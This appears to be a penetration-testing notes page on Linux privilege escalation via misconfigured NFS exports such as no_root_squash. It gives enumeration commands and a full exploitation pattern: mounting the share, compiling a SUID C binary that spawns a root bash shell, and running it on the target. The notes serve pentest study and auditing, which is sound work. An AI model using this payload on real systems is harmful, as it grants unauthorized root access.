---
title: "NFS Share Misconfigurations | Linux Privilege Escalation"
description: >-
  NFS share privilege escalation notes for no_root_squash, exported writable
  shares, attacker-mounted filesystems, and SUID payload validation.
icon: network-wired
layout:
  title:
    visible: true
---

# NFS Shares

Misconfigured NFS exports can allow local privilege escalation when a writable share is exported with dangerous options such as `no_root_squash`. In that case, root on the attacker machine may create files on the share that keep root ownership when accessed from the target.

## Methodology

* Enumerate NFS exports from the target and attacker machine.
* Look for writable shares and dangerous export options such as `no_root_squash` or `no_all_squash`.
* Mount the share from an attacker machine and create the smallest SUID proof of concept needed to validate impact.

## Quick Checks

On the target:

```bash
cat /etc/exports
showmount -e localhost
grep no_root_squash /etc/exports
```

From an attacker machine:

```bash
showmount -e target_ip
```

## Dangerous Export Options

| Option | Risk |
| --- | --- |
| `no_root_squash` | Remote root may keep root ownership on files created inside the export. |
| `rw` | Allows writing into the exported share. |
| `no_all_squash` | Users may keep their original UID/GID mapping. |
| Broad client ranges | More hosts can mount and interact with the export. |

## Exploitation Pattern

On the attacker machine:

```bash
mkdir /tmp/nfs
mount -t nfs target_ip:/shared/folder /tmp/nfs
cd /tmp/nfs
cat > privesc.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>

int main() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
    return 0;
}
EOF
gcc privesc.c -o privesc
chmod +s privesc
```

On the target:

```bash
/shared/folder/privesc
```

## Validation Notes

```bash
ls -la /shared/folder/privesc
id
```

If the binary is not owned by root or the SUID bit does not survive, the export is probably squashing root or mounted with restrictive options.
